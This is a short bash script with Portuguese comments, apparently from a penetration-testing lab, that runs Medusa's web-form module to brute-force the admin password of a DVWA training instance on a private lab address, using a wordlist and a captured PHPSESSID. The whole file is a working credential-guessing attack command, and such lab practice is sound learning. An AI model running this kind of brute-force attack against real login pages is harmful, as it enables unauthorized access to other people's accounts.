#!/bin/bash
# Automacao de tentativas de login no DVWA usando o modulo web-form do Medusa.
# Antes de rodar: fazer login manual uma vez no navegador, deixar o nivel de
# seguranca do DVWA em "Low" e pegar o PHPSESSID atual no DevTools (aba Application/Cookies).
# Uso: ./03_dvwa_bruteforce.sh <ip_do_alvo> <phpsessid>

ALVO="${1:-192.168.56.102}"
PHPSESSID="${2:?Informe o PHPSESSID capturado no navegador, ex: ./03_dvwa_bruteforce.sh 192.168.56.102 8f3a2c1b9e0d4f6a7b5c3d2e1f0a9b8c}"
DIR="$(dirname "$0")/.."

medusa -h "$ALVO" \
  -u admin \
  -P "$DIR/wordlists/senhas.txt" \
  -M web-form \
  -m FORM:"/dvwa/login.php:username=^USER^&password=^PASS^&Login=Login:F=Login failed" \
  -m COOKIE:"security=low; PHPSESSID=$PHPSESSID" \
  -T 10
